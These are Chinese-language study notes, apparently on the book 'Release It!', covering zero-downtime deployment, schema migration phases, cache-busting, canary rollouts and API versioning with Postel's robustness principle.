| 1 | **为切换做准备要多久？** | **可变基础设施**：把文件复制到位，以便你能快速更新一个符号链接或目录引用。**不可变基础设施**：部署一个新镜像所需的时间 |
| 2 | **停止接受新请求后，"排空"（drain）活动要多久？** | **对一个无状态微服务可能只有一两秒**；**对一个带粘性会话附着的前端服务器，可能很长 —— 你的会话超时加上你的最大会话时长**。<br>**注意：你可能对"一个会话能活跃多久"没有上界，尤其当你无法区分 bot、爬虫和人类时！应用中任何被阻塞的线程也会堵住排空 —— 那些卡住的请求看起来像有价值的工作，但绝对不是。**<br>**你可以观察负载直到足够多地排空、然后放心地杀掉进程；也可以挑一个"足够好"的时间上限。规模越大，你越可能只想要那个时间上限，好让整个过程更可预测。** |
| 3 | **应用这些变更要多久？** | **如果只需要一次 symlink 更新，这可能非常快。** 对**可丢弃基础设施**，不存在"应用变更"这回事 —— 那是"在一个新版本上拉起一个新实例"，**这种情况下这段时间与 drain 期重叠**。另一方面，**如果你的部署需要你手工复制归档或编辑配置文件，这可能要花上一阵子 —— 不过嘿，至少它还会更容易出错！** |
| 4 | **在某台机器上启动新发布之后，那个实例多久才能准备好接收负载？** | **这不只是你的运行时的启动时间。许多应用在加载完缓存、预热好 JIT、建立好数据库连接等等之前，是没准备好处理负载的。把负载发到一台还没开门营业的机器上，你要么看到服务器错误，要么看到那些"不幸成为第一批进门者"的请求的极长响应时间。** |

> [!tip] 宏观时间框架
> **宏观时间框架包裹住所有微观时间段，再加上一些准备和清理工作。准备工作涉及你能在不打扰应用当前版本的前提下做的所有事。在这段时间里，旧版本仍然在所有地方运行，但推送新内容和新资产是安全的（只要它们有新的路径或 URL）。**

> [!abstract] 关键的观念转变
> **一旦我们把部署理解为"一段时间跨度"，我们就可以动员应用来帮助它自己的部署。**
> **这样，应用就能抹平那些通常导致我们为部署而停机的东西：schema 变更和协议版本。**

**13.5.3 Relational Database Schemata（p250）**

> [!warning] 数据库变更是"计划内停机"的主要驱动因素之一
> **数据库变更 —— 特别是对关系型数据库的 schema 变更 —— 是"计划内停机"背后的驱动因素之一。只要多一些思考和准备，我们就能消除对戏剧性的、不连续的、引发停机的变更的需求。**
>
> **你大概已经有一个迁移框架（migrations framework）了。如果没有，那绝对是起点。与其通过 admin CLI 跑裸 SQL 脚本，你应该有程序化的控制来把你的 schema 版本向前滚。**（**能向后滚也对测试有好处。**）

> [!tip] Expansion（扩展）阶段 —— 完全安全、可在代码上线前应用的 schema 变更
> **有些 schema 变更是完全安全的，可以在铺开代码之前应用：**
> - **添加一个表**
> - **添加视图**
> - **给表添加一个可空（nullable）列**
> - **添加别名（aliases）或同义词（synonyms）**
> - **添加新的存储过程**
> - **添加触发器（triggers）**
> - **把现有数据复制到新表或新列**
>
> **所有这些都涉及"添加东西"，所以我把这称为 schema 变更的 expansion（扩展）阶段。**
> **主要判据是：这里的任何东西都不会被当前应用使用。这就是对数据库触发器要谨慎的原因 —— 只要那些触发器是无条件的（nonconditional）且不可能抛出错误，那么添加它们就是安全的。**

> [!info] Shim（垫片）与表拆分（p251）
> **我们今天在现代应用架构里不常见到触发器。我提到它们的主要原因，是它们让我们可以创建"shim（垫片）"。**
> **在木工里，shim 是一片薄木片，用来填补两个结构相接处的缝隙。在部署里，shim 是一小段代码，帮助把应用的旧版本和新版本接合起来。**
>
> 例：**假设你决定拆分一张表。**
> **在准备阶段，你添加新表。一旦上线开始，有些实例会读写新表，另一些还在使用旧表。这意味着：有可能某个实例在被关闭之前，刚好把数据写进了旧表。而你准备阶段复制到新表里的东西不会包含那个新实体 —— 于是它就丢了。**
>
> **Shim 通过桥接旧结构与新结构来解决这个问题**：例如，**旧表上的一个 INSERT 触发器可以抽出相应字段并同时插入到新表**；同理，**新表上的一个 UPDATE 触发器也可以对旧表发出一次更新**。**你通常需要 shim 在两个方向上处理 insert、update 和 delete。**
>
> > [!warning] 小心无限循环
> > **务必小心不要造成一个无限循环：插入到旧表触发插入到新表，后者又触发插入到旧表，如此往复。**

> [!note] 两个诚实的提醒
> 1. **每一个变更搞半打 shim 看起来是很多工作。确实是。那就是把变更批量打包进一次发布的代价。** 本章后面讲 **"trickle-then-batch"（先滴流、后批量）** 迁移策略时，我们会看到如何通过**做更多、更小的发布**来用更少的努力完成同样的工作。
> 2. **别忘了在真实数据样本上测试它们。我见过很多迁移在生产中失败，因为测试环境里只有那些友善的、礼貌的、QA 友好的数据。忘了那个吧。你需要在所有奇怪的数据上测试 —— 那些存在了好几年的、熬过了多年的 DBA 操作、schema 变更和应用变更的数据。**
>
> **绝对不要依赖应用当前声称什么是合法的！** 当然，每个新用户都必须挑选三个关于宠物、汽车和运动队的安全问题 —— **但你仍然有一些来自"你采用那些问题之前的日子"的用户记录。会有些人十年没登录过，在你现在要求的字段上有一堆 NULL。**
> **换言之：会存在一些绝对不可能由你今天这个应用产生出来的数据。这就是为什么你必须在真实生产数据的副本上测试。**

**13.5.4 Schemaless Databases（p252）**

> [!question] 如果你用的不是关系型数据库，那你就没事了 —— 部署上没有任何工作要做。开玩笑的！
> **一个"无 schema"数据库只在不关数据库引擎的事的意义上是无 schema 的。你的应用则完全是另一回事。它期待从数据库返回的文档、值或图节点具有某种结构。所有旧文档都能在你的应用新版本上工作吗？**
>
> **我是说"所有"旧文档 —— 一直回溯到你创建的第一个客户记录。** 很可能你的应用随时间演化了，而那些文档的旧版本现在可能甚至**读不出来**。
>
> **更难的是：你的数据库可能有一幅"拼布"般的文档，全部由不同的应用版本创建，有些还在不同时间点被加载、更新和存储过。其中一些文档会变成定时炸弹（time bombs）。如果你今天试着读其中一个，你的应用会抛出异常并加载失败。无论那个文档曾经是什么，它实际上已经不存在了。**

> [!tip] 三种处理方式
>
> **方式一：让你的应用能读取曾经创建过的任何版本。**
> 每新增一个文档版本，就在**"翻译流水线（translation pipeline）"的尾部增加一级**。顶层 reader 检测文档写的是哪个版本，然后把它"注入"流水线，经由相应的 translator 逐级转换，直到文档完全是最新的。
>
> > [!info] 建议复习原书图表：第 253 页 - 翻译流水线
> > **Reader（detect version and dispatch）→ V1 Reader → V2 Translator → V2 Reader → V3 Translator → … → Vn Reader → Current Doc。**
> > 核心结论：**阅读路径是一条"逐级升版"的管道，每一级只知道如何从上一版升到下一版。**
> >
> > **一个麻烦（wrinkle）：如果文档格式在过去某个时点被拆分过，那么流水线也必须拆分**（见第 253 页下图：Doc A 一路翻译，中途分叉出 Doc B 的 V2 Translator）。
> > **它必须要么对调用方产出多个文档，要么把所有文档写回数据库然后重新发起读取 —— 第二次读取会检测到当前版本，需要零次翻译。**
>
> **这个方案的代价**：**如果这听起来工作量很大，那确实很大。所有版本排列组合都必须被测试覆盖，这意味着要把旧文档留作测试的种子数据。另外还有一个问题：随着流水线变深，翻译时间会线性增加。**
>
> **方式二：写一个迁移例程，在部署期间跑遍你的整个数据库。**
> **这在早期阶段会工作得很好，那时你的数据还很小。但到了后来，那次迁移会花上几分钟到几小时。你绝不会想要为了等迁移完成而停两小时机。**
> **相反，应用必须同时能读取新文档版本和旧版本。**
>
> > [!warning] 如果上线与数据迁移并发运行，会出现四种场景
> > 1. **旧实例读旧文档 → 没问题**
> > 2. **新实例读旧文档 → 没问题**
> > 3. **新实例读新文档 → 没问题**
> > 4. **旧实例读新文档 → 呃哦。大问题（Uh-oh. Big problem.）**
> >
> > **基于这个原因，最好是在运行数据迁移之前先把应用版本铺开。**
>
> **方式三（作者最喜欢的）："trickle, then batch"（先滴流，后批量）。**
> **在这个策略里，我们不把一次大规模迁移应用到所有文档上。相反，我们在新版本里加一些条件代码，在文档被触碰（touched）时就地迁移它们** —— 这会给每个请求增加一点延迟，**所以基本上是把批量迁移的时间摊销到很多个请求上**。
>
> > [!info] 建议复习原书图表：第 255 页 - trickle 迁移
> > **Load Document → Document Current? →（yes）Process Event → Send Response；（no）Update Document → Save in New Format → Process Event → Send Response**
> > 核心结论：**把"迁移"从一次集中作业，改造成"读写路径上的一个惰性升级步骤"。**
>
> **那些很久都没被触碰的文档怎么办？那就是"batch"那部分的用武之地。**
> **在这套机制在生产里跑了一段时间之后，你会发现最活跃的文档都已经更新了。现在你可以对剩余部分跑一次批量迁移。它与生产并发运行是安全的，因为已经没有旧实例了**（毕竟部署在几天或几周前就完成了）。**一旦批量迁移完成，你甚至可以再推一次部署，把对旧版本的条件检查移除。**
>
> **这种方式两全其美**：**它允许新应用版本的快速铺开，而无需为数据迁移停机。它利用了我们无中断地部署代码的能力，从而能在不再需要时移除那段迁移测试代码。**
>
> > [!warning] 主要限制
> > **你真的不应该让两个不同的、相互重叠的 trickle 迁移作用在同一个文档类型上。这可能意味着你需要把一些较大的设计变更拆分成多次发布。**
>
> **显然，"trickle, then batch" 并不只限于无 schema 数据库。你可以把它用在任何"通常要花太长时间、无法在部署期间执行"的大迁移上。**

**13.5.5 Web Assets（p255）**

> [!abstract] 三个必须处理的关注点
> **数据库不是唯一"版本很重要"的地方。如果你的应用包含任何种类的用户界面，那么你还有其他资产要操心：图片、样式表和 JavaScript 文件。**
> **在今天的应用里，前端资产版本与后端应用变更耦合得非常紧。确保用户拿到的资产与他们将要交互的后端实例兼容，是至关重要的。**
> **我们必须处理三个主要关注点：cache-busting（缓存破除）、versioning（版本化）和 session affinity（会话亲和性）。**

> [!tip] Cache-busting 的正确做法
> **静态资产应该始终带有"远期未来（far-future）"的缓存过期头。十年是一个合理的数字。**
> - **这对用户有帮助**：允许用户的浏览器尽可能多地缓存；
> - **这对你的系统有帮助**：减少冗余请求。
>
> **但当部署一次应用变更的时候，我们确实需要浏览器去获取脚本的新版本。"Cache busting"指的是任何一种说服浏览器 —— 以及所有中间代理和缓存服务器 —— 去获取"新的热货"的技术。**
>
> **有些 cache busting 库的做法是给 URL 加一个查询串**，刚好足以显示一个新版本。服务端应用发出的 HTML 把 URL 从这个：
> ```html
> <link rel="stylesheet" href="/styles/app.css?v=4bc60406"/>
> ```
> 更新成这个：
> ```html
> <link rel="stylesheet" href="/styles/app.css?v=a5019c6f"/>
> ```
>
> **作者更喜欢直接用 git commit SHA 作为版本标识符。我们不太在乎版本的具体内容，只需要它在 HTML 与资产之间匹配：**
> ```html
> <link rel="stylesheet" href="/a5019c6f/styles/app.css"/>
> <script src="/a5019c6f/js/login.js"></script>
> ```
>
> **静态资产的提供方式常常与应用页面不同。这就是为什么我喜欢把版本号放进 URL 或文件名，而不是放进查询串。那让我可以把旧版本和新版本放在不同的目录里。我也能快速查看某一个版本的内容，因为它们都在同一个顶层目录下。**

> [!warning] 一条网上的建议 —— 不要采纳
> **你会看到网上有些建议说：只用版本号做 cache busting，然后用 rewrite 规则把版本部分剥掉，让一个"未加修饰的路径"去查找真实文件。**
> **这假设了一次"大爆炸（big bang）"式部署和一次瞬时切换。它在我们想要的那种部署里行不通。**

> [!question] 如果你的应用和你的资产来自同一台服务器？
> **那你可能会遇到这个问题：浏览器从一个已更新的实例拿到了主页面，但当它请求一个新资产时被负载均衡到了一个旧实例上。那个旧实例还没被更新，所以它缺少新资产。**
> **在这种情况下，你有两个都可行的选项：**
> 1. **配置会话亲和性（session affinity），让来自同一用户的所有请求都去同一台服务器。任何卡在旧应用上的人继续用旧资产；任何在新应用上的人被提供新资产。**
> 2. **在开始激活新代码之前，把所有资产部署到每一台主机。这确实意味着你没有使用"不可变"部署风格，因为你必须修改已经在运行的实例。**
>
> **一般来说，把你的静态资产从一个独立的集群提供，大概更容易一些。**

**13.5.6 Rollout（p257）**

> [!abstract] 铺开新代码的时刻到了
> **具体机制会因你的环境和配置管理工具的选择而千差万别。我们先考虑一个"收敛"式基础设施，上面跑着会被施加变更的长寿机器。**
>
> **我们立刻要决定一次更新多少台机器。目标是零停机，所以整个过程中必须有足够多的机器处于运行并接受请求的状态来处理需求。显然那意味着我们不能同时更新所有机器。但反过来说，如果我们一次只更新一台，上线过程可能耗时长到无法接受。**
>
> **相反，我们通常考虑分批（batches）更新机器。** 假设我们有五个组，名为 **Alpha、Bravo、Charlie、Delta、Foxtrot**，上线过程如下：

| 步骤 | 动作 |
|---|---|
| 1 | **让 Alpha 停止接受新请求** |
| 2 | **等待负载从 Alpha 排空（drain）** |
| 3 | **运行配置管理工具来更新代码和配置** |
| 4 | **等待 Alpha 中所有机器的健康检查变绿** |
| 5 | **让 Alpha 开始接受请求** |
| 6 | **对 Bravo、Charlie、Delta、Foxtrot 重复该过程** |

> [!warning] 第一组应该是"金丝雀（canary）"组
> **你的第一个组应该是 canary 组。在那里停下来评估这次构建，然后再推进到下一组。**
> **在负载均衡器上用流量整形（traffic shaping）逐渐把流量爬升到 canary 组，同时盯着监控看指标里有没有异常：**
> - **记录的错误有没有大幅飙升？**
> - **延迟有没有明显上升？**
> - **或者 RAM 利用率？**
>
> **最好是在继续上线之前，先切断到那一组的流量并调查。**

> [!tip] 如何把流量从一台机器上摘掉：健康检查优于直接移除
> **要让流量不再去某台机器，我们可以简单地把它从负载均衡器池里移除。但那相当粗暴，而且可能不必要地打断进行中的请求。**
> **我更倾向于在机器上有一个健壮的健康检查。**
>
> **每一个应用和服务都应该包含一个端到端的"健康检查（health check）"路由。负载均衡器可以检查那个路由，看这个实例是否正在接受工作。它对监控和调试也有用。**
>
> **一个好的健康检查页面会报告：应用版本、运行时的版本、主机的 IP 地址、以及连接池、缓存和**断路器**的状态。**
>
> **有了这种健康检查，应用里一个简单的状态变更就能通知负载均衡器不要往这台机器发任何新工作。已有的请求会被允许完成。我们可以在推送代码之后启动服务时使用同一个标志位。**
> **在服务开始监听 socket 与它真正准备好工作之间，经常会流逝相当长的时间。服务应该以 "available" 标志设为 false 来启动，这样负载均衡器就不会过早地发送请求。**

> [!info] 建议复习原书图表：第 258 页 - 在现有集群里启动新机器
> 新旧实例同处一个集群，共享同一个 IP Addr；随着新机器起来并变健康，它们开始承担负载。
> 核心结论：**这要求你有会话粘性（session stickiness），否则同一个调用方在不同请求上会在新旧版本之间来回弹跳。**

> [!info] 建议复习原书图表：第 259 页 - 启动一个新集群后切换 IP
> 新机器先被检查健康与状态，然后把 IP 地址切换到新的池上。
> 核心结论：**这种情况下我们不太担心会话粘性，但切换 IP 的那一刻对未完成的请求可能是创伤性的（traumatic）。**
>
> **在非常频繁的部署下，你最好是在现有集群里启动新机器。那避免了打断打开的连接。在一个虚拟化企业数据中心里，这也是更容易接受的选择 —— 那里的网络不像云环境那样容易重新配置。**

> [!warning] 无论怎么铺开，有一条是普遍成立的
> **在所有这些模型下，机器上的内存会话数据都会丢失。你必须让这一点对用户透明。**
> **内存中的会话数据只应该是"别处可得信息"的一份本地缓存。把进程生命周期与会话生命周期解耦（Decouple the process lifetime from the session lifetime）。**

**13.5.7 Cleanup（p259）**

> [!abstract] 清理阶段
> **每台机器现在都应该在新代码上了。等一会儿，并盯着你的监控。在你确信新变更是好的之前，别急着切进清理模式。一旦那段宽限期（grace period）过去，就该撤销我们的一些临时变更了。**
>
> **移除 shim 是容易的部分。一旦每个实例都在新代码上，那些触发器就不再需要了，所以你可以直接删除它们。不过要把这个删除放进一个新的迁移里。**

> [!tip] Contraction（收缩）阶段：另一轮 schema 变更（p260）
> **现在也到了应用另一轮 schema 变更的时候了。这是"收缩（contraction）"，也就是把 schema 拧紧：**
> - **删除旧表**
> - **删除旧视图**
> - **删除旧列**
> - **删除不再使用的别名和同义词**
> - **删除不再被调用的存储过程**
> - **在新列上施加 NOT NULL 约束**
> - **施加外键约束**
>
> **这些大部分都相当显然。例外是那两类约束。**
>
> **我们只能在上线之后才添加约束。那是因为旧应用版本不知道如何去满足它们。跑在旧版本上的实例会开始在"原本完全没问题"的操作上抛错。这破坏了我们"不可察觉性（undetectability）"的原则。**

> [!note] 迁移框架的价值 & 时间有序序列
> **把 schema 变更这样拆分对你来说可能很容易。如果你用任何类型的迁移框架，你会更轻松。迁移框架把每一个单独的变更都作为代码库里一个受版本控制的资产保留下来。框架可以自动应用代码库里有、但 schema 里还没有的任何变更集。**
>
> **相比之下，旧式的 schema 变更依赖一个建模工具 —— 或者有时是一个"扮演建模工具"的 DBA —— 来一次性创建整个 schema。工具里的新修订会生成单个 SQL 文件来一次性应用所有变更。在这个世界里，你仍然可以把变更拆分成阶段，但需要更多努力：你必须显式地建模 expansions、给模型版本化，然后再建模 contractions 并再次版本化。**
>
> **无论你是手写迁移还是从工具生成，把所有 schema 变更的时间有序序列（time-ordered sequence）保留下来都是有帮助的 —— 它提供了一种通用的方式，在每个环境里测试那些变更。**
>
> **对无 schema 数据库，清理阶段是另一个跑一次性任务（one-shots）的时机。** 与关系型数据库的收缩阶段类似，**这是你删除不再使用的文档或键、或移除文档中不再需要的元素的时候。**
>
> **这个清理阶段也是复查你的 feature toggles（特性开关）的好时机。任何新的特性开关都应该默认设为"关"。清理阶段是复查它们、看你想启用哪些的好时机。也看看现有的设置：有没有哪些开关你不再需要了？把它们列入移除计划。**

#### 13.6 Deploy Like the Pros（p261）

> [!abstract] 观念变化
> **在 2000 年代末的那些旧日子里，部署是与设计完全不同的关注点。开发者构建软件，交付一个二进制和一份 readme 文件，然后运维开始工作。不再如此了。**
> **部署是频繁的，而且应该是无缝的。运维与开发之间的边界已经变成"分形（fractal）"的了。我们必须把我们的软件设计成可部署的，就像我们为生产而设计软件一样。**
>
> **但好消息！这并不只是给"已经落后于进度"的开发团队增加负担。为部署而设计，给了你"以小步骤做出大变更"的能力。**

> [!tip] 这一切都建立在"自动化动作与质量检查"的基础之上
> **你的构建流水线应该能够应用你的架构师、开发者、设计师、测试人员和 DBA 积累的全部智慧。这远远超出"在构建期间跑测试"的范畴。**
>
> 例：**有一个常见的遗漏会导致数小时的停机：在外键约束上忘记建索引。**
> - **如果你不在关系型世界里，这句话大概对你没多大意义。如果你在，它大概让你皱起脸说"哦，哎哟"。**
> - **为什么这样的遗漏会到达生产？**
>   - **一个答案通向黑暗面：如果你说"因为 DBA 没检查 schema 变更"，那你已经在那条阴郁的路上迈出了一步。**
>   - **另一种回答是："因为 SQL 很难解析，所以我们的构建流水线抓不到那个。"这个答案里含有解决方案的种子。**
>
> **如果你从"我的构建流水线应该能抓住所有这类机械性错误"这个前提出发，那么显然你应该开始用 SQL DDL 之外的东西来指定你的 schema 变更。**
> **无论你用一个自制的 DSL 还是一个现成的迁移库，都不那么重要。主要是要把 schema 变更变成数据，让构建流水线对 schema 变更有 X 光般的洞察力。然后它就能拒绝每一个"定义了外键约束却没有索引"的构建。**
>
> > **让人类定义规则。让机器执行规则。**
> > **当然这听起来像一部反乌托邦科幻片的配方，但它会让你的团队晚上睡得着，而不是向 Polycom 祈祷。**

#### 13.7 Wrapping Up（p262）

> [!note] 小结与过渡
> **要想成功，你的软件会被早早地、频繁地部署。这意味着部署这个动作是系统生命中必不可少的一部分。因此，值得把软件设计得易于部署。零停机是目标。**
>
> **更小、更容易的部署意味着你可以通过一系列小步骤做出大变更。这减少了对你的用户的打断 —— 无论他们是人类还是其他程序。**
>
> **到目前为止我们覆盖了部署的"内部"视图：如何组织对数据库 schema 和文档的变更、如何把代码铺到机器上、以及事后如何清理。**
> **现在是时候看你的软件如何与生态系统的其余部分相契合了。优雅地处理协议版本（protocol versions）是其中的一个关键方面，所以我们接下来就解决它。**

---

### 第 14 章 Handling Versions（p263）

> [!abstract] 本章定位：做一个好公民
> **我们现在知道如何把应用设计得易于部署、可重复部署。那意味着我们也有能力轻松、反复地改变我们的软件与世界其他地方对话的方式。**
> **然而，随着我们为增加功能而做出变更，我们需要小心不要破坏消费方应用。每当我们那样做，我们就强迫其他团队为了重新跑起来而做更多工作。如果我们团队制造出好几个其他团队的工作，那一定是哪里出了问题！**
>
> **如果我们多做一些自己这边的额外工作来维持兼容性，而不是把迁移成本推给其他团队，对每个人都更好。本章看的是：你的软件如何成为一个好公民（good citizen）。**

#### 14.1 Help Others Handle Your Versions（p263）

> [!tip] 三条前提性认知
> 1. **你的服务的不同消费方有不同的目标和需求。每个消费方应用都有自己的开发团队，按自己的节奏运作。**
> 2. **如果你希望别人尊重你的自主权，那你就必须尊重他们的。这意味着你不能强迫消费方去匹配你的发布节奏。他们不该为了让你能改你的 API 而不得不在你发新版的同时发一个新版本。**
> 3. **这在"你通过 Internet 提供 SaaS 服务"时显然成立，但它在一个组织内部、或者跨一个合作伙伴渠道时同样成立。**
>
> **试图协调消费方与提供方的部署是伸缩不了的。顺着你这次部署的涟漪效应走下去，你可能会发现整个公司都必须同时升级。这意味着：大多数服务的新版本应该是兼容的。**

**Nonbreaking API Changes（p263）**

> [!abstract] Postel 的健壮性原则（Robustness Principle）
> **在 TCP 规范里，Jon Postel 给了我们一条很好的原则，用来从五花八门的提供方构建健壮的系统。Postel 的健壮性原则说：**
>
> > **"Be conservative in what you do, be liberal in what you accept from others."**
> > **（在你所做的事情上保守，在你从别人那里接受的东西上宽容。）**
> > —— RFC 761 §2.10
>
> **它对整个 Internet 大体上是奏效的**（当然要受到第 11 章 **安全** 那一大堆警告的约束），**所以让我们看看能不能把这个原则应用到我们应用里的协议版本上。**

**把通信看成"分层的协议栈"：**

> [!note] 我们口中的"API"到底是一堆什么？
> **我们称为"API"的东西，实际上是软件之间一叠分层的协议（a layered stack of agreements）**。
> - **在底层，有些协议现在已经基础到我们几乎不谈论它们了**：例如，**你上一次见到一个跑 NetBIOS 而不是 TCP/IP 的网络是什么时候？**
> - **我们可以假定一定程度的共性**：**IP、TCP、UDP 和 DNS**。（**组播在你的网络里某些边界内可能被允许，但这只应在一组封闭的主机内使用。绝不要指望它能在不同网络之间被路由。**）
> - **在此之上，我们牢牢地处在"第 7 层"——应用层。消费方与提供方必须共享若干额外的协议才能通信。**
>
> **我们可以把这些协议想成是在以下情境中的约定：**
> 1. **连接握手与持续时间（Connection handshaking and duration）**
> 2. **请求分帧（Request framing）**
> 3. **内容编码（Content encoding）**
> 4. **消息语法（Message syntax）**
> 5. **消息语义（Message semantics）**
> 6. **授权与认证（Authorization and authentication）**

> [!question] 指定"我的 API 接受 HTTP"就够了吗？悲哀的是，不够。
> **如果你为"连接握手与持续时间"选择了 HTTP 家族（HTTP、HTTPS、HTTP/2），那么你会免费得到其他一些协议。例如 HTTP 的 `Content-Type` 和 `Content-Length` 头有助于请求分帧。**（**"分帧"是判断一个请求在入向字节流中从哪里开始、到哪里结束。**）**双方都可以在同名头部里协商内容编码。**
>
> **但 HTTP 规范是庞大的（HTTP/1.1 规范横跨五份 RFC：RFC7231 到 RFC7235）。**
> - **有多少 HTTP 客户端库会处理 "101 Switching Protocols" 响应？**
> - **有多少会区分 `Transfer-Encoding` 和 `Content-Encoding`？**
>
> **当我们说我们的服务接受 HTTP 或 HTTPS 时，我们通常的意思是：它接受 HTTP 的一个子集**，**对可接受的内容类型和 verb 有限制，并以一组受限的状态码和缓存控制头响应。它可能允许条件请求，也可能不允许。它几乎肯定会把 range 请求处理错。**
>
> **简而言之：我们构建的服务，是同意了标准的某个子集。**

> [!warning] 什么构成一次破坏性变更（breaking change）？
> **有了这种"通信是一叠分层协议"的视角，很容易看出什么构成破坏性变更：任何对先前协议的单方面破坏。**
>
> **我们应该能列出一份"会破坏协议"的变更清单：**
> - **拒绝一个此前可用的网络协议**
> - **拒绝此前可用的请求分帧或内容编码**
> - **拒绝此前可用的请求语法**
> - **拒绝此前可用的请求路由（无论 URL 还是队列）**
> - **在请求里添加必填字段**
> - **禁止请求中此前被允许的某部分可选信息**
> - **从响应中移除此前被保证的信息**
> - **要求更高的授权级别**

> [!tip] 请求与响应的不对称性（三种等价的表述）
> **你可能注意到我们对请求和响应的处理是不同的。Postel 的健壮性原则造成的就是这种不对称。**
>
> 可以用三种方式理解它：
> 1. **Postel 原则**：**我们总是可以接受得比从前更多，但绝不能接受得更少、或要求得更多。我们总是可以返回得比从前更多，但绝不能返回得更少。**
> 2. **协变请求 / 逆变响应（covariant requests and contravariant responses）**，或者 **Liskov 替换原则**。
> 3. **用"必填/可选参数的集合"来思考**（作者感谢 Clojure 的发明者 **Rich Hickey** 给了他这个视角）。**下列变更永远是安全的：**
>    - **要求的参数是此前必填参数的子集**
>    - **接受的参数是此前可接受参数的超集**
>    - **返回的值是此前返回值的超集**
>    - **对参数施加的约束是此前必填约束的子集**
>
> **反过来：不做那些事的变更必然是安全的。换言之，要求得比从前少是没问题的；接受比从前更多的可选信息是没问题的；返回得比变更前更多是没问题的。**
>
> **如果你的消息格式有机器可读的规范，你应该能够通过分析新规范相对于旧规范来验证这些性质。**

> [!warning] 一个必须解决的棘手问题：规范与现实之间的缝隙
> **在应用健壮性原则时会出现一个我们必须面对的难题：我们声称服务接受什么，与服务真正接受什么之间，可能存在缝隙。**
>
> 例：**假设一个服务接受带一个 `url` 字段的 JSON 载荷。你发现这个输入并没有被当作 URL 校验，只是被当作字符串接收、并当成字符串存进数据库。你想加一些校验，用（比如说）一个正则表达式检查这个值是不是合法的 URL。**
>
> **坏消息：这个服务现在会拒绝它此前接受的请求。那是一次破坏性变更。**
>
> **但是等一下！文档说要传进来一个 URL。任何别的东西都是坏输入，行为是未定义的。它可以做任何事 —— 对"未定义行为"的经典定义意味着它可以决定格式化你的硬盘。这都不重要。**
>
> > **一旦这个服务上线，它的实现就成了事实上的规范（de facto specification）。**

> [!note] 两类缝隙与两条处理规则
> **在文档化的协议与软件实际期望之间发现这样的缝隙是很常见的。我喜欢用生成式测试（generative testing）技术在发布软件之前找出这些缝隙。但一旦协议上线了，你该怎么办？你能不能收紧实现去匹配文档？不能。健壮性原则说我们别无选择，只能继续接受那些输入。**
>
> **类似的情况还会出现：调用方传了可接受的输入，但服务对它做了某种出乎意料的事情。** 也许是你的算法里有个边界情况；也许有人传进来一个空集合，而不是把那个集合元素从输入里省掉。**不管什么原因，某些行为"恰好能用"。同样，那不是规范的一部分，而是实现的产物（an artifact of the implementation）。同样，你没有自由去改变那个行为 —— 哪怕那是你从未打算支持的东西。**
>
> > **一旦服务是公开的，一个新版本就不能拒绝此前会被接受的请求。任何别的做法都是破坏性变更。**

> [!tip] 用 Swagger/OpenAPI 发布消息格式 + 双向测试
> **即便有这些警告，你仍然应该通过类似 Swagger/OpenAPI 的东西发布你的消息格式。那允许其他服务通过"针对规范编码"来消费你的服务；也允许你应用生成的测试去推动规范的边界。**
> **这能帮你找出那两类关键缝隙：**
> 1. **你的规范说的，与"你以为它说的"之间的缝隙；**
> 2. **规范说的，与你的实现所做的之间的缝隙。**
>
> **这是"入向（inbound）测试" —— 你操练自己的 API，确保它做你认为它做的事。**
> **即使你认为自己有一份很强的规范，这些缝隙也可能很大。**
>
> **我还建议针对你消费的服务运行随机化的、生成式测试：用它们的规范，但用你自己的测试，来看看你对规范的理解是否正确。这是"出向（outbound）测试" —— 你操练你的依赖，让它们按你认为它们应该的方式行动。**

> [!info] 真实案例：FIT 契约测试
> **我有一个项目，有一个由两个地理上分隔的团队共享的数据格式。我们讨论、协商并记录了一份我们都能支持的规范。但我们更进一步：作为消费方，我的团队编写了 FIT 测试，把规范里的每一个用例都演示出来。我们把这些看作契约测试（contract tests）。**
>
> **那套测试跑在另一个团队的 staging 系统上。仅仅"编写这些测试"这个动作，就暴露了大量我们此前没想到的边界情况。当几乎 100% 的测试在首次运行时失败时，我们才真正把规范细化。一旦所有测试都通过，我们对这次集成就有了很强的信心。**
>
> **事实上，我们的生产部署非常顺利，并且在那次集成上，第一年里没有任何运维故障。我认为如果让实现方来写这些测试，效果不会这么好。**
>
> **这种测试有时被称为"契约测试"，因为它们操练的是提供方的契约中"消费方关心的那部分"。如图所示，这类测试由调用方服务拥有，因此它们充当一个"提供方发生变更"的早期预警系统。**

**Breaking API Changes（p268）**

> [!warning] 走投无路时：确实需要一次破坏性变更
> **在穷尽了所有其他选项之后，你可能仍然发现一次破坏性变更是必需的。下面我们看当你必须做一些激烈的事时，如何帮助别人。**
>
> **第一个前提（也是唯一容易的一步）：真正地把一个版本号放进你的请求和应答消息格式里。**
> **注意：这是"格式本身的版本号"，不是你的应用的版本号。** 任何单个消费方大概一次只支持一个版本，**所以这不是为了让消费方自动跨版本桥接**。相反，**这个版本号在出问题的时候有助于调试**。

**运行示例：一个 P2P 借贷服务（收集贷款申请用于信用分析）的路由**

| Purpose | Verb | Route |
|---|---|---|
| Create a new application | POST | `/applications` |
| View the state of a specific application | GET | `/applications/:id` |
| Search for applications that match the query | GET | `/applications?q=query-string` |
| Create a new borrower | POST | `/borrower` |
| View the state of a borrower | GET | `/borrower/:id` |
| Update the state of a borrower | PUT | `/borrower/:id` |

> [!note] 为何需要破坏性变更
> **那个服务上线了，运行得很好。事实证明：一个成功的服务比一个没用的服务需要更频繁地被改变。所以自然而然地，新需求出现了。**
> - **一方面，贷款请求的表示（representation）对于超出最初那个简单 UI 的需求来说，已经无力到无可救药了。更新后的 UI 需要显示更多信息，并支持多语言和多币种。**
> - **另一方面，事实证明一个法律实体在不同时间既可以是 borrower 也可以是 lender，但每一个都只能在特定国家（它们注册成立的那些国家）运营。**
>
> **于是我们有两处破坏性变更要处理：`/request` 路由返回的数据，以及需要用更通用的东西替换 `/borrower` 路由。**

> [!question] HTTP 给了我们几种处理这些变更的选项。没有一种是漂亮的。
>
> | # | 方案 | 优点 | 缺点 |
> |---|---|---|---|
> | **1** | **在 URL 上加一个版本判别符**（作为前缀或查询参数）。**这是实践中最常见的做法。** | **容易路由到正确的行为；URL 可以被分享、存储、发邮件，无需任何特殊处理；你还可以查日志看随着时间有多少消费方在用每个版本；对消费方来说，扫一眼就能确认自己在用哪个版本** | **同一个实体的不同表示看起来像是不同的资源 —— 这在 REST 世界里是个大忌（a big no-no）** |
